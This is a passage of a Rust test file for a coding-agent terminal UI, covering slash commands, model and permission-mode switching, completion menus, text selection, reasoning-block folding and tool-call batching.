/// saved the runtime's own text — errors, approval previews, compaction
/// warnings — went back to the old language while the UI stayed in the new.
#[test]
fn a_new_runtime_speaks_the_language_the_screen_is_in() {
    for lang in [Lang::En, Lang::Zh] {
        let mut app = App::new();
        app.global_config_path = None;
        assert!(app.handle_slash_command(&format!("/lang {}", lang.as_setting())));
        assert!(app.handle_slash_command("/clear"));
        assert_eq!(app.lang, lang);
        assert_eq!(app.runtime.ui_lang(), lang, "after /clear");
    }
}

#[test]
fn model_command_resolves_aliases_persists_and_keeps_session() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    app.global_config_path = Some(dir.path().join("config.toml"));
    let original_session = app.session_id.clone();
    assert!(
        original_session.is_some(),
        "test relies on persisted session"
    );

    assert!(app.handle_slash_command("/model flash"));
    assert_eq!(app.configured_model, deep_code_agent::DEEPSEEK_FLASH);
    let contents = std::fs::read_to_string(app.global_config()).unwrap();
    // The CANONICAL id is what gets persisted, not the alias that was typed —
    // so the assertion is written against the constant rather than a literal,
    // and a future rename has to come here and mean it.
    assert!(
        contents.contains(deep_code_agent::DEEPSEEK_FLASH),
        "a resolved alias must persist the canonical id, got: {contents}"
    );
    assert_eq!(
        app.session_id, original_session,
        "config switch must resume the same session"
    );

    assert!(app.handle_slash_command("/model pro"));
    assert_eq!(app.configured_model, deep_code_agent::DEEPSEEK_V4_PRO);

    assert!(app.handle_slash_command("/model flash"));
    assert_eq!(app.configured_model, deep_code_agent::DEEPSEEK_FLASH);

    assert!(app.handle_slash_command("/model unknown-model"));
    assert!(app.status.contains("无法识别该模型"));
    assert!(!app.status.contains("unknown-model"));
    assert!(app.status.contains(deep_code_agent::DEEPSEEK_V4_PRO));
    assert!(app.status.contains(deep_code_agent::DEEPSEEK_FLASH));
    assert_eq!(app.configured_model, deep_code_agent::DEEPSEEK_FLASH);

    assert!(app.handle_slash_command("/model"));
    assert!(app.model_picker_open());
    app.model_picker_cancel();
    assert!(app.status.contains("取消"));

    // The real slash-command path clears the composer after dispatch. The
    // picker is command-owned, so that cleanup must leave its inline menu up.
    let mut submitted = App::new();
    submitted.input = "/model".to_string();
    submitted.input_cursor = submitted.input.chars().count();
    submitted.submit();
    assert!(submitted.model_picker_open());
    assert!(submitted.completion_open());
    submitted.model_picker_cancel();
}

#[test]
fn model_updates_report_the_active_settings_and_their_sources() {
    const CHILD: &str = "DEEP_CODE_MODEL_FEEDBACK_TEST_CHILD";
    if std::env::var_os(CHILD).is_none() {
        let home = tempfile::tempdir().unwrap();
        let status = std::process::Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "app::tests::model_updates_report_the_active_settings_and_their_sources",
            ])
            .env(CHILD, "1")
            .env("HOME", home.path())
            .env("USERPROFILE", home.path())
            .env_remove("DEEP_CODE_MODEL")
            .env("DEEP_CODE_REASONING_EFFORT", "max")
            .env_remove("DEEPSEEK_API_KEY")
            .status()
            .unwrap();
        assert!(
            status.success(),
            "model feedback test child failed: {status}"
        );
        return;
    }

    let workspace = tempfile::tempdir().unwrap();
    let project = workspace.path().join(".deep-code/config.toml");
    let project_settings = "[provider]\nmodel = \" pro \"\nreasoning_effort = \"high\"\n";
    std::fs::create_dir_all(project.parent().unwrap()).unwrap();
    std::fs::write(&project, project_settings).unwrap();
    let mut app = App::launch(LaunchConfig {
        workspace: Some(workspace.path().to_path_buf()),
        ..LaunchConfig::default()
    })
    .unwrap();
    app.lang = Lang::En;
    app.global_config_path = Some(workspace.path().join("global.toml"));
    let session = app.session_id.clone();
    let flash = deep_code_agent::DEEPSEEK_FLASH;
    let pro = deep_code_agent::DEEPSEEK_V4_PRO;
    let assert_feedback = |app: &App, saved: String| {
        assert!(
            app.status.contains(&format!("{pro} (project config)")),
            "{}",
            app.status
        );
        assert!(app.status.contains("max (environment)"), "{}", app.status);
        assert!(
            matches!(app.history.last(), Some(HistoryCell::System { text })
            if text.contains(&saved) && text.contains(&app.status))
        );
    };

    assert!(app.handle_slash_command("/model flash"));
    assert_feedback(&app, format!("Saved {flash} as the global default model."));

    assert!(app.handle_slash_command("/model"));
    let picker = app.model_picker.as_mut().unwrap();
    picker.selected_model = picker
        .models
        .iter()
        .position(|model| model == flash)
        .unwrap();
    picker.selected_effort = picker
        .efforts
        .iter()
        .position(|effort| effort == "low")
        .unwrap();
    app.model_picker_accept();
    assert_feedback(
        &app,
        format!("Saved {flash} and low thinking as global defaults."),
    );

    let global = AgentConfig::load_with(app.global_config_path.clone(), None, &|_| None).config;
    assert_eq!(global.resolved_model().unwrap(), flash);
    assert_eq!(global.reasoning_effort.as_setting(), "low");
    assert_eq!(std::fs::read_to_string(project).unwrap(), project_settings);
    assert_eq!(app.session_id, session);
}

#[test]
fn an_unknown_configured_model_cannot_replace_a_live_session() {
    const CHILD: &str = "DEEP_CODE_UNKNOWN_MODEL_TEST_CHILD";
    if std::env::var_os(CHILD).is_none() {
        let home = tempfile::tempdir().unwrap();
        let status = std::process::Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "app::tests::an_unknown_configured_model_cannot_replace_a_live_session",
            ])
            .env(CHILD, "1")
            .env("HOME", home.path())
            .env("USERPROFILE", home.path())
            .env_remove("DEEP_CODE_MODEL")
            .env_remove("DEEPSEEK_API_KEY")
            .status()
            .unwrap();
        assert!(
            status.success(),
            "model validation test child failed: {status}"
        );
        return;
    }

    let workspace = tempfile::tempdir().unwrap();
    let launch = LaunchConfig {
        workspace: Some(workspace.path().to_path_buf()),
        ..LaunchConfig::default()
    };
    let mut app = App::launch(launch.clone()).unwrap();
    let current = Arc::clone(&app.runtime);
    let session = app.session_id.clone();
    let config = workspace.path().join(".deep-code/config.toml");
    std::fs::create_dir_all(config.parent().unwrap()).unwrap();
    std::fs::write(config, "[provider]\nmodel = \"unknown-model\"\n").unwrap();

    let Err(error) = App::launch(launch) else {
        panic!("launch must reject an unknown model");
    };
    let message = error.to_string();
    assert!(message.contains("unknown model"));
    assert!(!message.contains("unknown-model"));
    assert!(app.handle_slash_command("/clear"));
    assert_eq!(app.status, error.user_message(app.lang));
    assert!(Arc::ptr_eq(&app.runtime, &current));
    assert_eq!(app.session_id, session);
}

#[test]
fn model_picker_navigates_both_rows_without_applying() {
    let mut app = App::new();
    app.configured_model = AgentConfig::builtin().model;
    app.configured_reasoning = "high".to_string();
    app.open_model_picker();
    let picker = app.model_picker.as_ref().expect("picker open");
    assert_eq!(picker.models.len(), 2);
    assert_eq!(
        picker.models[picker.selected_model],
        deep_code_agent::DEEPSEEK_FLASH
    );
    assert_eq!(picker.focus, ModelPickerFocus::Model);
    assert_eq!(picker.efforts, ["none", "low", "high", "max"]);
    assert_eq!(picker.efforts[picker.selected_effort], "high");
    let initial_model = picker.selected_model;
    app.completion_down();
    assert_ne!(app.completion.as_ref().unwrap().selected, initial_model);
    assert_eq!(
        app.completion.as_ref().unwrap().kind,
        CompletionKind::ModelPicker
    );
    app.model_picker_accept_selection();
    let picker = app.model_picker.as_ref().unwrap();
    assert_eq!(
        picker.models[picker.selected_model],
        deep_code_agent::DEEPSEEK_V4_PRO
    );
    assert_eq!(
        app.model_picker.as_ref().unwrap().focus,
        ModelPickerFocus::Reasoning
    );
    assert_eq!(
        app.completion.as_ref().unwrap().kind,
        CompletionKind::ReasoningPicker
    );
    let initial_effort = app.model_picker.as_ref().unwrap().selected_effort;
    app.completion_down();
    assert_ne!(app.completion.as_ref().unwrap().selected, initial_effort);
    // Cancel at the second step to verify the draft never applies here.
    app.model_picker_cancel();
    assert!(app.model_picker.is_none());
    assert!(!app.model_picker_open());
    assert_eq!(app.configured_model, deep_code_agent::DEEPSEEK_FLASH);
}

#[test]
fn shift_tab_cycles_permission_mode_with_yolo_confirm() {
    use deep_code_agent::PermissionMode;
    let mut app = App::new();
    assert_eq!(app.permission_mode(), PermissionMode::Default);

    app.cycle_permission_mode();
    assert_eq!(app.permission_mode(), PermissionMode::AcceptEdits);
    // Entering Yolo first requests a confirmation frame.
    app.cycle_permission_mode();
    assert_eq!(app.permission_mode(), PermissionMode::AcceptEdits);
    assert_eq!(app.yolo_confirmation, YoloConfirmation::AwaitingDraw);
    let size = Size::new(80, 24);
    app.yolo_confirmation.set_visible(Some(size));
    app.yolo_confirmation.on_input_idle();
    app.yolo_confirmation.set_visible(Some(size));
    app.yolo_confirmation.on_input_idle();
    app.handle_yolo_key(YoloKey::F2);
    assert_eq!(app.permission_mode(), PermissionMode::AcceptEdits);
    app.handle_yolo_key(YoloKey::F7);
    assert_eq!(app.permission_mode(), PermissionMode::Yolo);
    assert_eq!(app.yolo_confirmation, YoloConfirmation::Inactive);

    // From Yolo it wraps back to Default (no confirm to leave).
    app.cycle_permission_mode();
    assert_eq!(app.permission_mode(), PermissionMode::Default);
}

#[test]
fn cancelling_yolo_confirmation_requires_a_new_draw() {
    use deep_code_agent::PermissionMode;
    let mut app = App::new();
    app.permission_mode.set(PermissionMode::AcceptEdits);
    app.cycle_permission_mode();
    let size = Size::new(80, 24);
    app.yolo_confirmation.set_visible(Some(size));
    app.yolo_confirmation.on_input_idle();
    app.yolo_confirmation.set_visible(Some(size));
    app.yolo_confirmation.on_input_idle();
    app.cancel_yolo_confirmation();
    assert_eq!(app.yolo_confirmation, YoloConfirmation::Inactive);

    app.cycle_permission_mode();
    app.yolo_confirmation.on_input_idle();
    assert_eq!(app.yolo_confirmation, YoloConfirmation::AwaitingDraw);
    app.handle_yolo_key(YoloKey::F2);
    assert_eq!(app.yolo_confirmation, YoloConfirmation::Inactive);
    assert_eq!(app.permission_mode(), PermissionMode::AcceptEdits);
}

#[test]
fn lang_command_switches_live_and_persists() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    app.global_config_path = Some(dir.path().join("config.toml"));
    assert_eq!(app.lang, Lang::Zh);

    // Bare /lang reports the current language without touching config.
    assert!(app.handle_slash_command("/lang"));
    assert!(app.status.contains("中文"), "{}", app.status);
    assert!(!app.global_config().exists());

    // /lang en switches immediately, persists, and confirms in English.
    assert!(app.handle_slash_command("/lang en"));
    assert_eq!(app.lang, Lang::En);
    let contents = std::fs::read_to_string(app.global_config()).unwrap();
    assert!(contents.contains("language = \"en\""));
    assert!(app.status.contains("English"), "{}", app.status);

    // Runtime swaps must not flip the language back.
    assert!(app.handle_slash_command("/clear"));
    assert_eq!(app.lang, Lang::En);
    assert!(app.status.contains("New conversation"), "{}", app.status);

    // Unknown value is rejected without changing anything.
    assert!(app.handle_slash_command("/lang jp"));
    assert_eq!(app.lang, Lang::En);
    assert!(app.status.contains("jp"), "{}", app.status);

    // And back to Chinese.
    assert!(app.handle_slash_command("/lang zh"));
    assert_eq!(app.lang, Lang::Zh);
    assert!(
        std::fs::read_to_string(app.global_config())
            .unwrap()
            .contains("language = \"zh\"")
    );
}

#[test]
fn logout_removes_key_from_global_config() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    app.global_config_path = Some(dir.path().join("config.toml"));

    assert!(app.handle_slash_command("/apikey sk-0123456789abcdef"));
    assert!(
        std::fs::read_to_string(app.global_config())
            .unwrap()
            .contains("api_key")
    );

    assert!(app.handle_slash_command("/logout"));
    assert!(
        !std::fs::read_to_string(app.global_config())
            .unwrap()
            .contains("api_key")
    );
}

#[test]
fn slash_menu_filters_navigates_and_completes() {
    let mut app = App::new();
    app.push_char('/');
    assert!(app.completion_open(), "typing '/' opens the command menu");
    app.push_char('h');
    app.push_char('e');
    let menu = app.completion.as_ref().expect("menu open");
    assert_eq!(menu.kind, CompletionKind::Slash);
    assert_eq!(menu.items.len(), 1);
    assert_eq!(menu.items[0].0, "/help");

    let ready = app.accept_completion();
    assert!(ready, "argless command is ready to run");
    assert_eq!(app.input, "/help");
    assert!(!app.completion_open());

    // Argument-taking command completes with a trailing space, not ready.
    app.input.clear();
    app.push_char('/');
    app.push_char('r');
    app.push_char('e');
    let ready = app.accept_completion();
    assert!(!ready);
    assert_eq!(app.input, "/restore ");

    // After a space the slash menu stays closed.
    app.push_char('x');
    assert!(!app.completion_open());
}

#[test]
fn file_menu_completes_trailing_at_token() {
    let mut app = App::new();
    app.workspace_files = vec![
        "Cargo.toml".to_string(),
        "src/main.rs".to_string(),
        "src/markdown.rs".to_string(),
    ];
    for ch in "see @ma".chars() {
        app.push_char(ch);
    }
    let menu = app.completion.as_ref().expect("file menu open");
    assert_eq!(menu.kind, CompletionKind::File);
    assert!(menu.items.iter().any(|(value, _)| value == "src/main.rs"));

    app.completion_down();
    app.completion_up();
    let ready = app.accept_completion();
    assert!(!ready);
    assert!(app.input.starts_with("see src/ma"), "input: {}", app.input);
    assert!(app.input.ends_with(' '));
    assert!(!app.input.contains('@'), "@ marker is stripped");

    // An email-like token does not start with '@' → no menu.
    app.input.clear();
    for ch in "mail a@b".chars() {
        app.push_char(ch);
    }
    assert!(!app.completion_open());
}

#[test]
fn escape_closes_completion_before_clearing_input() {
    let mut app = App::new();
    app.push_char('/');
    app.push_char('h');
    assert!(app.completion_open());

    app.handle_escape();
    assert!(!app.completion_open(), "first Esc closes the menu");
    assert_eq!(app.input, "/h", "input preserved");

    app.handle_escape();
    assert!(app.input.is_empty(), "second Esc clears input");
    assert!(!app.should_quit);
}

/// Recalling a prompt closes the completion menu. Left open, it went on
/// completing the text the recall replaced, and Enter or Tab applied it to the
/// recalled prompt: `/c`, Ctrl+P, Enter ran `/clear` instead of sending it;
/// `@ma`, Ctrl+P, Tab put a path in place of its last word — for this prompt
/// the tail of an image chip, so the chip broke and the picture went. (↑ never
/// got this far: an open menu takes it.) Walking back to the draft brings its
/// own menu back, since that text was being typed.
#[test]
fn recalling_a_prompt_closes_the_completion_menu() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    app.workspace_files = vec!["src/main.rs".to_string()];
    for ch in "look at this ".chars() {
        app.push_char(ch);
    }
    assert!(app.attach_image(write_test_png(dir.path(), "shot.png")));
    let recalled = app.input.clone();
    app.remember_prompt(&recalled);
    app.clear_input();

    for typed in ["/c", "@ma"] {
        for ch in typed.chars() {
            app.push_char(ch);
        }
        let menu = app.completion.clone();
        assert!(menu.is_some(), "sanity: {typed} opens a menu");

        app.history_prev();
        assert_eq!(app.input, recalled);
        assert!(
            !app.completion_open(),
            "{typed}: the menu outlived its text"
        );

        app.history_next();
        assert_eq!(app.input, typed, "the draft is back");
        assert_eq!(app.completion, menu, "{typed}: and so is its menu");
        app.clear_input();
    }
}

/// Ctrl+C clears the composer and the menu with it. The menu used to stay,
/// completing nothing, and Enter applied it: `/c`, Ctrl+C, Enter ran `/clear`.
#[test]
fn clearing_the_composer_closes_the_completion_menu() {
    let mut app = App::new();
    app.push_char('/');
    app.push_char('c');
    assert!(app.completion_open(), "sanity: /c opens the command menu");

    app.handle_ctrl_c();

    assert!(app.input.is_empty());
    assert!(!app.completion_open(), "the menu outlived its text");
}

/// A menu is applied only while the draft would still offer it. Every route
/// that replaces the draft closes the menu (above); this is what keeps the next
/// route that forgets from running a command nobody chose, or from putting a
/// path in place of whatever the draft now ends with. Compared on the entries,
/// not on the shape of the last word: `@src/lib.rs` is a token the file menu
/// completes, just not with this menu's `src/main.rs`.
#[test]
fn a_menu_the_draft_would_not_offer_is_not_applied() {
    let mut app = App::new();
    app.workspace_files = vec!["src/main.rs".to_string(), "src/lib.rs".to_string()];

    // A menu moved through is still the draft's own: it applies the entry picked.
    app.push_char('/');
    app.push_char('c');
    app.completion_down();
    let menu = app.completion.as_ref().expect("menu open");
    let picked = menu.items[menu.selected].0.clone();
    assert_ne!(menu.selected, 0, "sanity: moved off the first entry");
    app.accept_completion();
    assert_eq!(app.input, picked);

    // Replaced behind the menu's back, which is what a route that forgets does.
    for (typed, replaced) in [
        ("/c", "/model"),
        ("@ma", "look at @src/lib.rs"),
        ("@ma", "look at this"),
    ] {
        app.clear_input();
        for ch in typed.chars() {
            app.push_char(ch);
        }
        assert!(app.completion_open(), "sanity: {typed} opens a menu");
        app.input = replaced.to_string();
        app.cursor_to_end();

        assert!(
            !app.accept_completion(),
            "{typed}'s menu applied to {replaced:?}"
        );
        assert_eq!(app.input, replaced);
        assert!(!app.completion_open(), "and the stale menu is gone");
    }
}

#[tokio::test]
async fn approval_a_key_resolves_for_session() {
    let mut app = App::new();
    app.pending_approval = Some(deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
        network: false,
        call_id: "call_1".to_string(),
        tool_name: "mock_echo".to_string(),
        description: "echo".to_string(),
        arguments: serde_json::json!({}),
        risk_level: deep_code_agent::RiskLevel::Low,
        requires_sandbox: false,
        read_only: true,
        matched_rule: None,
        justification: None,
        resolved_target: None,
        preview: None,
        safety_notes: Vec::new(),
    });

    app.approve_pending_tool_for_session();

    assert!(app.pending_approval.is_none());
    assert!(app.is_streaming);
    assert!(app.status.contains("已批准（本会话）"), "{}", app.status);
}

#[test]
fn multiline_paste_collapses_to_placeholder_and_expands_on_send() {
    let mut app = App::new();
    for ch in "看这个 ".chars() {
        app.push_char(ch);
    }
    app.paste_str("line1\nline2\nline3".to_string());

    // Composer shows a compact chip, not the raw content.
    assert!(app.input.contains("[粘贴 #1 +3 行]"));
    assert!(!app.input.contains("line2"));
    assert_eq!(app.pasted_blocks.len(), 1);

    // Sent form expands the chip back to the real content.
    let sent = app.expand_pasted(&app.input);
    assert!(sent.contains("line1\nline2\nline3"));
    assert!(!sent.contains("[粘贴"));
}

#[test]
fn short_single_line_paste_stays_inline() {
    let mut app = App::new();
    app.paste_str("quick".to_string());
    assert_eq!(app.input, "quick");
    assert!(app.pasted_blocks.is_empty());
}

#[test]
fn long_single_line_paste_collapses_with_char_count() {
    let mut app = App::new();
    app.paste_str("x".repeat(200));
    assert!(app.input.contains("[粘贴 #1 · 200 字]"));
    assert_eq!(app.pasted_blocks.len(), 1);
}

#[test]
fn ctrl_w_deletes_previous_word() {
    let mut app = App::new();
    for ch in "hello world".chars() {
        app.push_char(ch);
    }
    app.delete_word_back();
    assert_eq!(app.input, "hello ");
    assert_eq!(app.input_cursor, 6);
    app.delete_word_back();
    assert_eq!(app.input, "");
}

#[test]
fn ctrl_u_and_ctrl_k_kill_line_segments() {
    let mut app = App::new();
    for ch in "abcdef".chars() {
        app.push_char(ch);
    }
    app.cursor_left();
    app.cursor_left();
    app.cursor_left(); // cursor at index 3 (between c and d)
    app.kill_to_line_end();
    assert_eq!(app.input, "abc");
    app.kill_to_line_start();
    assert_eq!(app.input, "");
}

#[test]
fn word_movement_jumps_between_words() {
    let mut app = App::new();
    for ch in "foo bar baz".chars() {
        app.push_char(ch);
    }
    assert_eq!(app.input_cursor, 11);
    app.word_left();
    assert_eq!(app.input_cursor, 8); // start of "baz"
    app.word_left();
    assert_eq!(app.input_cursor, 4); // start of "bar"
    app.word_right();
    assert_eq!(app.input_cursor, 7); // end of "bar"
}

fn snapshot(lines: &[&str]) -> TranscriptSnapshot {
    TranscriptSnapshot {
        x: 0,
        y: 0,
        width: 80,
        height: 10,
        scroll_top: 0,
        lines: lines.iter().map(|s| (*s).to_string()).collect(),
        fold_headers: Vec::new(),
    }
}

#[test]
fn slice_by_display_cols_handles_cjk_boundaries() {
    assert_eq!(slice_by_display_cols("hello", 1, 4), "ell");
    // "你好世界" = 8 display cols; cols [2,6) spans 好世.
    assert_eq!(slice_by_display_cols("你好世界", 2, 6), "好世");
    // A CJK char straddling the boundary is kept whole.
    assert_eq!(slice_by_display_cols("你好", 1, 2), "你");
}

#[test]
fn drag_selection_extracts_multiline_text() {
    let mut app = App::new();
    // text origin x = snapshot.x + 1 = 1; row 0 = line 0.
    app.set_transcript_snapshot(snapshot(&["first line", "second line", "third"]));

    // Drag from line 0 col 6 ("line") to line 1 col 7 ("second ").
    app.selection_begin(1 + 6, 0);
    app.selection_update(1 + 7, 1);
    let text = app.selection_finish().expect("non-empty selection");
    assert_eq!(text, "line\nsecond ");
}

#[test]
fn plain_click_makes_no_selection() {
    let mut app = App::new();
    app.set_transcript_snapshot(snapshot(&["abc"]));
    app.selection_begin(2, 0);
    app.selection_update(2, 0); // no movement
    assert!(app.selection_finish().is_none());
    assert!(app.selection.is_none());
}

#[test]
fn mouse_outside_transcript_clears_selection() {
    let mut app = App::new();
    app.set_transcript_snapshot(snapshot(&["abc"]));
    app.selection_begin(200, 200); // outside
    assert!(app.selection.is_none());
}

/// A click on a folded reasoning header unfolds exactly that block, and a
/// second click folds it back. The row is a header, so nothing is copied.
#[test]
fn a_click_on_a_reasoning_header_folds_and_unfolds_that_block() {
    let mut app = App::new();
    app.history.push(HistoryCell::user("hi"));
    app.history.push(HistoryCell::Reasoning {
        text: "deep thought".to_string(),
        expanded: false,
    });
    // Indexed off the end: the transcript already opens with a welcome cell.
    let index = app.history.len() - 1;
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(1, FoldTarget::HistoryReasoning(index))],
        ..snapshot(&["› hi", "▸ ✻ 思考 · 1 行"])
    });

    app.mouse_press(1, 1);
    assert!(
        app.mouse_release(1, 1).is_none(),
        "a click on a header copies nothing"
    );
    assert!(
        matches!(&app.history[index], HistoryCell::Reasoning { expanded, .. } if *expanded),
        "the clicked block must have unfolded"
    );

    app.mouse_press(1, 1);
    app.mouse_release(1, 1);
    assert!(
        matches!(&app.history[index], HistoryCell::Reasoning { expanded, .. } if !*expanded),
        "a second click must fold it back"
    );
}

/// A drag that STARTS on a header is a selection, not a fold: the header is a
/// perfectly ordinary place to begin selecting from, and folding the block
/// under the cursor mid-drag would be a trap.
#[test]
fn a_drag_from_a_reasoning_header_selects_instead_of_folding() {
    let mut app = App::new();
    app.history.push(HistoryCell::Reasoning {
        text: "deep thought".to_string(),
        expanded: false,
    });
    let index = app.history.len() - 1;
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(0, FoldTarget::HistoryReasoning(index))],
        ..snapshot(&["▸ ✻ 思考 · 1 行", "more text"])
    });

    app.mouse_press(1, 0);
    app.selection_update(1 + 4, 1);
    let copied = app.mouse_release(1 + 4, 1);
    assert!(copied.is_some(), "a drag copies its selection");
    assert!(
        matches!(&app.history[index], HistoryCell::Reasoning { expanded, .. } if !*expanded),
        "dragging from a header must not fold the block"
    );
}

/// The streaming block is not in `history` yet, so its header has to reach the
/// live turn instead — otherwise the block the user most wants to open (the one
/// currently growing) would be the one row that cannot be clicked.
#[test]
fn a_click_on_the_live_reasoning_header_expands_the_streaming_block() {
    use crate::active_turn::ActiveTurn;

    let mut app = App::new();
    let mut turn = ActiveTurn::default();
    turn.push_reasoning_delta("thinking");
    app.active_turn = Some(turn);
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(0, FoldTarget::LiveReasoning)],
        ..snapshot(&["▸ ✻ 思考 · 1 行"])
    });

    app.mouse_press(1, 0);
    app.mouse_release(1, 0);
    assert!(
        app.active_turn.as_ref().unwrap().reasoning_expanded,
        "the live block must have unfolded"
    );
}

/// Only a header row is clickable. Clicking the body of an EXPANDED block must
/// stay a plain click — a user reading it will click in the text, and folding
/// the block shut under them would be the same trap as the drag case.
#[test]
fn a_click_inside_the_body_of_an_expanded_block_does_nothing() {
    let mut app = App::new();
    app.history.push(HistoryCell::Reasoning {
        text: "deep thought".to_string(),
        expanded: true,
    });
    let index = app.history.len() - 1;
    // Header on row 0; the body occupies row 1 and is deliberately absent from
    // `reasoning_headers`.
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(0, FoldTarget::HistoryReasoning(index))],
        ..snapshot(&["▾ ✻ 思考 · 1 行", "deep thought"])
    });

    app.mouse_press(1, 1);
    app.mouse_release(1, 1);
    assert!(
        matches!(&app.history[index], HistoryCell::Reasoning { expanded, .. } if *expanded),
        "a click in the body must leave the block open"
    );
}

/// Drive one tool call through the event stream exactly the way the runtime
/// does: started, then finished with a result.
fn finish_tool(
    app: &mut App,
    turn: &deep_code_agent::TurnId,
    id: &str,
    tool: &str,
    status: deep_code_agent::ToolResultStatus,
) {
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
        turn_id: turn.clone(),
        tool_call_id: deep_code_agent::ToolCallId(id.to_string()),
        tool_name: tool.to_string(),
        arguments: serde_json::json!({ "path": "src/lib.rs" }),
    });
    app.apply_runtime_event(RuntimeEvent::ToolCallFinished {
        turn_id: Some(turn.clone()),
        tool_call_id: deep_code_agent::ToolCallId(id.to_string()),
        result: deep_code_agent::ToolResult {
            call_id: id.to_string(),
            tool_name: tool.to_string(),
            status,
            content: format!("{tool} output").into(),
            details: None,
        },
    });
}

/// The sizes of every folded run in the transcript, in order.
fn batch_sizes(app: &App) -> Vec<usize> {
    app.history
        .iter()
        .filter_map(|cell| match cell {
            HistoryCell::ToolBatch { entries, .. } => Some(entries.len()),
            _ => None,
        })
        .collect()
}

/// Several quiet calls in one run become ONE cell, so the transcript carries a
/// single summary row for them instead of a call line and a result line each.
#[test]
fn consecutive_quiet_calls_fold_into_one_batch() {
    use deep_code_agent::ToolResultStatus::Success;

    let mut app = App::new();
    let turn = deep_code_agent::TurnId("turn_1".to_string());
    finish_tool(&mut app, &turn, "call_1", "read_file", Success);
    finish_tool(&mut app, &turn, "call_2", "read_file", Success);
    finish_tool(&mut app, &turn, "call_3", "shell", Success);

    assert_eq!(batch_sizes(&app), vec![3]);
    assert!(
        app.history
            .iter()
            .all(|cell| !matches!(cell, HistoryCell::ToolCall { .. })),
        "every folded call must leave no standalone cell behind: {:?}",
        app.history
    );
    let folded = app.history.iter().find_map(|cell| match cell {
        HistoryCell::ToolBatch { entries, expanded } => Some((entries, expanded)),
        _ => None,
    });
    let (entries, expanded) = folded.expect("one batch");
    assert!(!expanded, "a run arrives folded");
    assert_eq!(entries[0].tool_name, "read_file");
    assert_eq!(entries[2].tool_name, "shell");
}

/// A failure is the thing a reader most needs, so it is never counted into a
/// summary — and because it is pushed as an ordinary cell it also ends the run,
/// leaving the calls either side as their own honest nodes.
#[test]
fn a_failed_call_stays_visible_and_splits_the_run() {
    use deep_code_agent::ToolResultStatus::{Error, Success};

    let mut app = App::new();
    let turn = deep_code_agent::TurnId("turn_1".to_string());
    finish_tool(&mut app, &turn, "call_1", "read_file", Success);
    finish_tool(&mut app, &turn, "call_2", "read_file", Error);
    finish_tool(&mut app, &turn, "call_3", "read_file", Success);

    assert_eq!(batch_sizes(&app), vec![1, 1]);
    assert!(
        app.history.iter().any(|cell| matches!(
            cell,
            HistoryCell::ToolResult {
                status: deep_code_agent::ToolResultStatus::Error,
                ..
            }
        )),
        "the failure must have a visible cell of its own: {:?}",
        app.history
    );
}

/// A tool that writes, a sub-agent, a background job, and anything nobody
/// classified: all of them stay visible, and all of them end the run they land
/// in rather than being averaged into a summary around them.
#[test]
fn state_changing_and_watched_tools_never_fold_and_break_the_run() {
    use deep_code_agent::ToolResultStatus::Success;

    for tool in [
        "write_file",
        "apply_patch",
        "job",
        "agent",
        "brand_new_tool",
    ] {
        let mut app = App::new();
        let turn = deep_code_agent::TurnId("turn_1".to_string());
        finish_tool(&mut app, &turn, "call_1", "read_file", Success);
        finish_tool(&mut app, &turn, "call_2", tool, Success);
        finish_tool(&mut app, &turn, "call_3", "read_file", Success);

        assert_eq!(batch_sizes(&app), vec![1, 1], "{tool} must split the run");
        assert!(
            !app.history.iter().any(|cell| matches!(
                cell,
                HistoryCell::ToolBatch { entries, .. }
                    if entries.iter().any(|entry| entry.tool_name == tool)
            )),
            "{tool} must never be folded into a summary"
        );
        assert!(
            app.history.iter().any(|cell| matches!(
                cell,
                HistoryCell::ToolCall { tool_name, .. } if tool_name == tool
            )),
            "{tool} must keep its own cell"
        );
    }
}

/// A click on a batch's summary row opens it, and a second click folds it back
/// — the same mechanism as the reasoning block.
#[test]
fn a_click_on_a_tool_batch_header_folds_and_unfolds_it() {
    use deep_code_agent::ToolResultStatus::Success;

    let mut app = App::new();
    let turn = deep_code_agent::TurnId("turn_1".to_string());
    finish_tool(&mut app, &turn, "call_1", "read_file", Success);
    let index = app.history.len() - 1;
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(0, FoldTarget::HistoryToolBatch(index))],
        ..snapshot(&["▸ ⏺ 1 file(s) read"])
    });

    app.mouse_press(1, 0);
    app.mouse_release(1, 0);
    assert!(
        matches!(&app.history[index], HistoryCell::ToolBatch { expanded, .. } if *expanded),
        "the clicked run must have opened"
    );

    app.mouse_press(1, 0);
    app.mouse_release(1, 0);
    assert!(
        matches!(&app.history[index], HistoryCell::ToolBatch { expanded, .. } if !*expanded),
        "a second click must fold it back"
    );
}

/// A quiet call draws no row of its own while it runs — so there is nothing for
/// the reader to watch appear and then blink into a summary. A call that writes,
/// or one a human has to answer, keeps its row (and its clock) as before.
///
/// Its **output** stays out too, for the same reason: a line that appears and is
/// then swallowed churns exactly as a command does, and because the transcript
/// is bottom-anchored it also drags everything below it up and down.
#[test]
fn a_quiet_running_call_draws_nothing_but_a_watched_one_draws_both() {
    use deep_code_agent::{ToolCallId, TurnId};
    use serde_json::json;

    let mut app = App::new();
    let turn = TurnId("turn_1".to_string());
    app.is_streaming = true;
    let quiet = ToolCallId("call_1".to_string());
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
        turn_id: turn.clone(),
        tool_call_id: quiet.clone(),
        tool_name: "read_file".to_string(),
        arguments: json!({ "path": "src/lib.rs" }),
    });
    let emit_output = |app: &mut App, id: &ToolCallId, text: &str| {
        let mut turn = app.active_turn.take().expect("turn");
        turn.append_tool_output(id, text);
        app.active_turn = Some(turn);
    };
    emit_output(&mut app, &quiet, "compiling deep-code\n");

    let preview = app.active_turn.as_ref().expect("turn").preview_cells();
    assert!(
        preview.is_empty(),
        "a quiet call draws nothing at all: {preview:?}"
    );

